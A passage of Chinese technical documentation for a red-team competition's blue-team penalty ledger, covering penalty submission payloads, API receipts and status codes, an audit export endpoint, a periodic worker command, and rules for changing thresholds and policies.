  "deduction_basis_points": 975,
  "reason": "checkpoint.scan.threshold_3; competition.behavior.threshold_10"
}
```

环境默认请求——缺省 `objective_key`，`deduction_basis_points` 只含行为比例：

```json
{
  "request_id": "blue-ledger-8b1a…",
  "assignment_id": "assignment-red-team-a-01",
  "scenario_revision_id": "sha256:scenario-revision",
  "generation": 0,
  "version": 13,
  "deduction_basis_points": 500
}
```

业务比例为 0 的检查点也照常提交（bp 可能只有行为那部分），不会因存在 objective 指令而免于行为扣分。发布器当前不发送 `use_environment_default`：对 objective 一律提交合并后的最终比例，对环境默认缺省 `objective_key` 提交行为比例，无需"恢复默认"这一路径。

平台返回 `202` 回执（逐条保存到发布状态）：

```json
{
  "request_id": "blue-ledger-9c3f2a1b…",
  "request_version": 13,
  "accepted_version": 13,
  "applied_version": 13
}
```

- `request_version` = 本次指令版本；`accepted_version` = 平台当前已接收版本；`applied_version` = 后台投影已应用版本，可能落后。平台后台每约 3 秒处理一批。
- 相同 `request_id` + 相同载荷重复提交幂等，直接返回已有回执；同 ID 异载荷、旧版本、同版本异载荷返回 `409`。
- 状态码：`202` 已接收、`400` 参数错误、`401` 凭据无效、`403` 发布者/比赛/蓝席不匹配、`409` 目标上下文或版本冲突、`429` 限流（带 `Retry-After`）、`503` 存储临时失败。
- 发布器要求 `response.request_id == payload.request_id`、`request_version == version`、`accepted_version ≥ version`，否则视为无效回执。

### 4. 独立导出

```http
GET /v1/blue/penalty/export
```

导出内容与轮询账本一致，但用途是审计和归档。重点字段包括：

- `checkpoints.*.alerts`：检查点累计有效告警；
- `competition.alerts`：整场行为累计有效告警；
- `windows`：每个已提交窗口及其中的告警 ID；
- `evidence_refs`、`occurrence_count`：原始证据索引；
- `reasons`：固定原因码、阈值、比例和解释文本；
- `version`、`contract_version`：可重放的版本绑定。

状态文件采用临时文件写入后原子替换，适合被定时备份或在比赛结束后复制到归档目录。

## 九、周期运行方式

如果告警由本地归档产生，可以使用：

```bash
cat >/data/blue-penalty/checkpoint-scores.json <<'JSON'
{"flag-01": 100, "flag-02": 150}
JSON
python -m scripts.blue_team.penalty_worker \
  --state /data/blue-penalty/campaign-01-team-a.json \
  --campaign-id campaign-01 \
  --team-id team-a \
  --business-log /data/exports/access.jsonl \
  --telemetry-event /data/exports/events.jsonl \
  --checkpoint-scores /data/blue-penalty/checkpoint-scores.json \
  --competition-base-score 1000 \
  --settle-delay 60 \
  --interval 30
```

如果来源是平台观测导出，把 `--business-log/--telemetry-event` 换成 `--export-url`、`--export-state` 和 `--export-output-dir`。worker 每次读取或拉取归档、重新运行两个确定性检测器，默认等待 60 秒结算延迟后再按 `window_id` 提交结果。这个延迟覆盖最长的 60 秒蜜罐窗口，避免窗口仍可能追加日志时先产生临时扣分。因为告警 ID 稳定、账本按 ID 去重，进程重启或重复读取不会重复扣分。比赛结束时用同一账本提交一次 `finalize=true`，使行为调整分进入 B 榜。

如果平台已经有实时告警服务，也可以跳过 worker，直接调用窗口提交接口；两种方式产生相同的账本格式和版本语义。

## 十、当前边界和后续修改规则

- `red_session_correlation` 只做审计，不产生正式扣分。
- 模型 agent 不直接写入 `effective_alert_count`；若未来纳入计分，必须先固定模型、提示词、输出 schema、版本和去重键。
- 业务日志与遥测告警默认不跨来源自动合并，避免仅凭时间相近把两个独立行为错误归并。
- 原始事件量、日志缺失和传感器异常应进入数据质量诊断，不应自动转换成选手扣分。
- 修改阈值、窗口、严重级别权重或原因文本时，必须更新对应 `*-policy.v1.json`、本契约和测试；策略版本变更后应产生新的 `contract_version` 或策略摘要。
- 平台只接受完整、版本绑定的账本快照，不自行重算比例，避免平台和检测器使用不同的去重口径。
